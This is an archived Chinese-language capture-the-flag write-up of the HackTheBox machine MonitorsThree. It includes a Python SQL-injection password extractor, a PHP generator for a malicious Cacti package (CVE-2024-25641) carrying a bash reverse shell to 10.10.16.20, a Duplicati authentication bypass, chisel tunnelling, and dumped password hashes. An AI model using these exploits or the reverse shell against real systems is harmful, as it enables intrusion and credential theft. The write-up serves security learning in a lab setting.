---
title: Machine - MonitorsThree
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2024/12/machine-monitorsthree
published_at: '2024-12-08'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- HackTheBox
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:823363cd63be43983cf64eeb97be864361f531990a493247682da1917209769e
---

> **原文标题**：Machine - MonitorsThree
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2024/12/machine-monitorsthree>
> **发布日期**：2024-12-08 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# MonitorsThree

## 0x1 nmap

```bash
nmap -T4 -v -A 10.129.231.115

PORT     STATE    SERVICE VERSION
22/tcp   open     ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 86:f8:7d:6f:42:91:bb:89:72:91:af:72:f3:01:ff:5b (ECDSA)
|_  256 50:f9:ed:8e:73:64:9e:aa:f6:08:95:14:f0:a6:0d:57 (ED25519)
80/tcp   open     http    nginx 1.18.0 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD
|_http-server-header: nginx/1.18.0 (Ubuntu)
|_http-title: Did not follow redirect to http://monitorsthree.htb/
8084/tcp filtered websnp
Device type: webcam|general purpose
Running (JUST GUESSING): Linux 2.6.X|4.X|5.X (86%), AXIS embedded (86%)
OS CPE: cpe:/o:linux:linux_kernel:2.6.17 cpe:/h:axis:210a_network_camera cpe:/h:axis:211_network_camera cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:linux:linux_kernel:2.6.32
Aggressive OS guesses: AXIS 210A or 211 Network Camera (Linux 2.6.17) (86%), Linux 4.15 - 5.8 (85%), Linux 5.4 (85%), Linux 5.3 - 5.4 (85%), Linux 2.6.32 (85%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 0.001 days (since Wed Aug 28 22:22:49 2024)
Network Distance: 2 hops
TCP Sequence Prediction: Difficulty=260 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 587/tcp)
HOP RTT       ADDRESS
1   817.52 ms 10.10.16.1
2   817.51 ms 10.129.231.115
```

就发现一个特殊端口 8084，可用于无线服务(CPE 路由器)

## 0x2 Web-80

![image.png](./images/01.webp)

首页业务介绍有网络监控、路由交换、无线服务、安全防火墙,发现有登录的功能和恢复密码功能

![image.png](./images/02.webp)

但是恢复密码只有在 admin 用户时候才可行

![image.png](./images/03.webp)

```bash
ffuf -u "http://monitorsthree.htb" -H "HOST: FUZZ.monitorsthree.htb" -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 500 -mc all -fc 200

cacti                  [Status:302, Size: 0, Words: 1, Line: 1, Duration: 5601ms]
```

CACTI 还有另一个登录端点，版本号为 `1.2.26`

![image.png](./images/04.webp)

Cacti 是一个开源的、基于 Web 的网络监控和绘图工具。它通常用于通过数据可视化来监控网络流量、服务器性能和其他基础设施指标。它使用 SNMP（简单网络管理协议）从网络设备收集数据并以图形格式呈现,1.2.27 之前的 Cacti 版本中存在任意文件写入漏洞实现 RCE
<https://nvd.nist.gov/vuln/detail/CVE-2024-25641>

<https://github.com/Cacti/cacti/security/advisories/GHSA-7cmj-g5qc-pj88>

测试发现在忘记密码页面处存在 sql 注入,发现是时间盲注,类似如下

但是 sqlmap 太久了于是写个脚本读取密码,

```python
import string
import requests
from concurrent.futures import ThreadPoolExecutor

URL = 'http://monitorsthree.htb/forgot_password.php'
CHARSET = string.ascii_letters + string.digits
SUCCESS = 'Successfully sent password'
PAYLOAD = "admin' AND SUBSTR(password,{},1)='{}' -- -"

password = ''
MAX_THREADS = 5  # 控制并发线程数

def test_char(pos, char):
    with requests.Session() as session:
        resp = session.post(URL, data={'username': PAYLOAD.format(pos, char)})
        if SUCCESS in resp.text:
            return char
    return None

with ThreadPoolExecutor(max_workers=MAX_THREADS) as executor:
    while True:
        futures = {executor.submit(test_char, len(password) + 1, char): char for char in CHARSET}
        for future in futures:
            result = future.result()
            if result:
                password += result
                print(f'\rPassword: {password}', end='')
                break
        else:
            break
```

解密得到 `31a181c8372e3afc59dab863430610e8:greencacti2001`,于是可以登录,我们可以用下面的脚本生成恶意包然后导入进行 RCE

```php
<?php

$xmldata = "<xml>
   <files>
       <file>
           <name>resource/shell.php</name>
           <data>%s</data>
           <filesignature>%s</filesignature>
       </file>
   </files>
   <publickey>%s</publickey>
   <signature></signature>
</xml>";
$filedata = '<?php exec("/bin/bash -c \'bash -i >& /dev/tcp/10.10.16.20/9999 0>&1\'"); ?>';
$keypair = openssl_pkey_new();
$public_key = openssl_pkey_get_details($keypair)["key"];
openssl_sign($filedata, $filesignature, $keypair, OPENSSL_ALGO_SHA256);
$data = sprintf($xmldata, base64_encode($filedata), base64_encode($filesignature), base64_encode($public_key));
openssl_sign($data, $signature, $keypair, OPENSSL_ALGO_SHA256);
file_put_contents("shell.xml", str_replace("<signature></signature>", "<signature>".base64_encode($signature)."</signature>", $data));
system("cat shell.xml | gzip -9 > shell.xml.gz; rm shell.xml");
?>
```

该脚本创建一个 XML 结构，并使用 PHP 文件 (resource/test.php) 作为负载。它使用 OpenSSL 生成密钥对、对数据进行签名并为文件数据和整个 XML 内容创建签名。最后保存 XML 内容,将其压缩为.gz文件,并删除原始 XML 文件运行脚本,将创建一个名为 `shell.xml.gz` 的文件
最后去访问上传的路径 `http://cacti.monitorsthree.htb/cacti/resource/shell.php`

![937ce58c2dab62a78d0324147f4c1d9.png](./images/05.webp)

![image.png](./images/06.webp)

## 0x3 Shell as www-data

然后开始搜索最后找到了 `/var/www/html/cacti/include/config.php`,

```php
$database_type     = 'mysql';
$database_default  = 'cacti';
$database_hostname = 'localhost';
$database_username = 'cactiuser';
$database_password = 'cactiuser';
$database_port     = '3306';
$database_retries  = 5;
$database_ssl      = false;
$database_ssl_key  = '';
$database_ssl_cert = '';
$database_ssl_ca   = '';
$database_persist  = false;
```

于是连接一下数据库,

```bash
mysql -u cactiuser -p cacti
```

可以得到 hash

```sql
show databases;
use cacti;
show tables;
select * from user_auth;
+----------+--------------------------------------------------------------+--------------------------+
| username | password                                                     | email_address            |
+----------+--------------------------------------------------------------+--------------------------+
| admin    | $2y$10$tjPSsSP6UovL3OTNeam4Oe24TSRuSRRApmqf5vPinSer3mDuyG90G | marcus@monitorsthree.htb |
| guest    | $2y$10$SO8woUvjSFMr1CDo8O3cz.S6uJoqLaTe6/mvIcUuXzKsATo77nLHu | guest@monitorsthree.htb  |
| marcus   | $2y$10$Fq8wGXvlM3Le.5LIzmM9weFs9s6W2i1FLg3yrdNGmkIaxo79IBjtK | marcus@monitorsthree.htb |
+----------+--------------------------------------------------------------+--------------------------+
```

识别后发现是Blowfish,于是跑一下 hashcat 得到 `marcus:12345678910`,这里限制了 ssh

![image.png](./images/07.webp)

于是直接 su 切换用户

## 0x4 Shell as marcus

![image.png](./images/08.webp)

先拿下 user,然后拿到 id_rsa 换成 ssh 连接,直接 shell 有点卡,跑了一下 linpeas 发现正在运行 docker 容器和一些可疑端口

![image.png](./images/09.webp)

![image.png](./images/10.webp)

![image.png](./images/11.webp)

Docker 桥接网络(br-c7b83e1b07b0 和 docker0)和虚拟以太网接口(veth6b05aae)的存在表明系统正在运行 Docker 容器

![image.png](./images/12.webp)

还发现了备份解决方案 Duplicati,Duplicati 是一款开源备份软件,旨在使用 Google Drive、Amazon S3、Microsoft OneDrive 等服务安全地在线存储加密备份。它允许用户将文件和目录备份到各种远程和本地存储选项,同时确保数据在传输和静态期间加密。
<https://medium.com/@STarXT/duplicati-bypassing-login-authentication-with-server-passphrase-024d6991e9ee>
把上面发现的可疑端口 8200 直接端口转发出去

```
./chisel server -port 1111 --reverse --本地
./chisel.1 client -v 10.10.16.20:1111 R:8200:127.0.0.1:8200 --远程
```

![image.png](./images/13.webp)

然后找到了这篇文章来绕过登录验证,这里先需要我们去/opt/duplicati/config 路径下载 sqlite 文件
<https://medium.com/@STarXT/duplicati-bypassing-login-authentication-with-server-passphrase-024d6991e9ee>

![image.png](./images/14.webp)

我们可以看到 `server-passphrase (Base64)` 和 `server passphrase-salt`

```sql
-2||server-passphrase|Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho=
-2||server-passphrase-salt|xTfykWV1dATpFZvPhClEJLJzYA5A4L74hX7FK8XmY0I=
-2||server-passphrase-trayicon|7549f190-4e05-4a26-9881-c393db87a7a0
-2||server-passphrase-trayicon-hash|rtlFN5KV/zkxDncq+BneoAdqrJXuZYPB2jH8ydaVpxk=
```

然后去扒下前端的 js 代码

```javascript
$(document).ready(function() {
    var processing = false;

    $('#login-button').click(function() {

        if (processing)
            return;

        processing = true;

        // First we grab the nonce and salt
        $.ajax({
            url: './login.cgi',
            type: 'POST',
            dataType: 'json',
            data: {'get-nonce': 1}
        })
        .done(function(data) {
            var saltedpwd = CryptoJS.SHA256(CryptoJS.enc.Hex.parse(CryptoJS.enc.Utf8.parse($('#login-password').val()) + CryptoJS.enc.Base64.parse(data.Salt)));

            var noncedpwd = CryptoJS.SHA256(CryptoJS.enc.Hex.parse(CryptoJS.enc.Base64.parse(data.Nonce) + saltedpwd)).toString(CryptoJS.enc.Base64);

            $.ajax({
                url: './login.cgi',
                type: 'POST',
                dataType: 'json',
                data: {'password': noncedpwd }
            })
            .done(function(data) {
                window.location = './';
            })
            .fail(function(data) {
                var txt = data;
                if (txt && txt.statusText)
                    txt = txt.statusText;
                alert('Login failed: ' + txt);
                processing = false;
            });
        })
        .fail(function(data) {
            var txt = data;
            if (txt && txt.statusText)
                txt = txt.statusText;

            alert('Failed to get nonce: ' + txt);
            processing = false;
        });

        return false;
    });

});
```

重点关注变量 `var saltedpwd` 和 `var noncedpwd` 揭示了使用加密操作来验证用户身份。我们可以使用 BurpSuite 查看流量以了解身份验证的工作原理。第一个 POST 请求要求声明如下

![image.png](./images/15.webp)

如果查看响应则会发现 Nounce 和 Salt 的 JSON 响应这之前在数据库文件中找到的响应一样

![image.png](./images/16.webp)

然后在我随便输入密码为 zzz 时会被自动加密成下面这样

![image.png](./images/17.webp)

根据上面文章,了解其视觉工作原理后,我们可以尝试创建一个有效的noncedpwd来记录我们,步骤为 `Server-passphrase>Base64 Decode>To Hex`,命令如下

```bash
└─$ echo 'Wb6e855L3sN9LTaCuwPXuautswTIQbekmMAr7BrK2Ho=' | base64 -d | xxd -p -c 256
59be9ef39e4bdec37d2d3682bb03d7b9abadb304c841b7a498c02bec1acad87a
```

有了十六进制输出现在我们可以尝试在浏览器控制台中生成有效的密码。 noucepwd 的原始定义来自 login.js 的源代码如下

```js
var noncedpwd = CryptoJS.SHA256(CryptoJS.enc.Hex.parse(CryptoJS.enc.Base64.parse(data.Nonce) + saltedpwd)).toString(CryptoJS.enc.Base64);
```

然后还是需要拦截第一个 POST 请求以获取新的 Nonce(Nonce 为一次性的)

![image.png](./images/18.webp)

于是现在的加密代码为

```js
var noncedpwd = CryptoJS.SHA256(CryptoJS.enc.Hex.parse(CryptoJS.enc.Base64.parse('Qj2HOPO8kNzGVPLNSW2qPzsp/451n8ITkrly2+pSSl4=') + '59be9ef39e4bdec37d2d3682bb03d7b9abadb304c841b7a498c02bec1acad87a')).toString(CryptoJS.enc.Base64);
console.log(noncedpwd)
```

把得到的密码替换第二个包的密码,这里记得把密码进行 URL 编码

![image.png](./images/19.webp)

然后登录到界面并进入 Duplicati 仪表板,查看文档发现有很多种 root 的方式,我选择直接生成一份自己的 ssh 密钥然后替换为 root 的密钥

```bash
ssh-keygen -t rsa -b 4096 -f zzz
```

生成完然后写到靶机上,将此公钥放在名为 `authorized_keys` 的新文件夹下

![image.png](./images/20.webp)

这个选择要恢复的地址

![image.png](./images/21.webp)

下一个直接选 root.txt

![image.png](./images/22.webp)

这里都要在 source 文件夹下是因为这里是 docker 环境,然后创造完去

![image.png](./images/23.webp)

![image.png](./images/24.webp)

![image.png](./images/25.webp)

然后点 restore 就行

![image.png](./images/26.webp)

Hashes

```
root:$y$j9T$3TDQ3GS5lSkNwiN4EsxVB/$Jyu3CWLTQ4mIypw/03JOtPle6vdpaoY/x6J9brbV9P4:19869:0:99999:7:::
daemon:*:19579:0:99999:7:::
bin:*:19579:0:99999:7:::
sys:*:19579:0:99999:7:::
sync:*:19579:0:99999:7:::
games:*:19579:0:99999:7:::
man:*:19579:0:99999:7:::
lp:*:19579:0:99999:7:::
mail:*:19579:0:99999:7:::
news:*:19579:0:99999:7:::
uucp:*:19579:0:99999:7:::
proxy:*:19579:0:99999:7:::
www-data:*:19579:0:99999:7:::
backup:*:19579:0:99999:7:::
list:*:19579:0:99999:7:::
irc:*:19579:0:99999:7:::
gnats:*:19579:0:99999:7:::
nobody:*:19579:0:99999:7:::
_apt:*:19579:0:99999:7:::
systemd-network:*:19579:0:99999:7:::
systemd-resolve:*:19579:0:99999:7:::
messagebus:*:19579:0:99999:7:::
systemd-timesync:*:19579:0:99999:7:::
pollinate:*:19579:0:99999:7:::
sshd:*:19579:0:99999:7:::
syslog:*:19579:0:99999:7:::
uuidd:*:19579:0:99999:7:::
tcpdump:*:19579:0:99999:7:::
tss:*:19579:0:99999:7:::
landscape:*:19579:0:99999:7:::
fwupd-refresh:*:19579:0:99999:7:::
usbmux:*:19861:0:99999:7:::
marcus:$y$j9T$E2hoLeuzugmRkxli4l2tW0$yW1Z2shW601aB1eqvybmrTri2Z6X6l9Wz5IIhK89Dd2:19861:0:99999:7:::
lxd:!:19861:::::::
mysql:!:19861:0:99999:7:::
Debian-snmp:!:19861:0:99999:7:::
dnsmasq:*:19863:0:99999:7:::
_laurel:!:19954:::::::
```
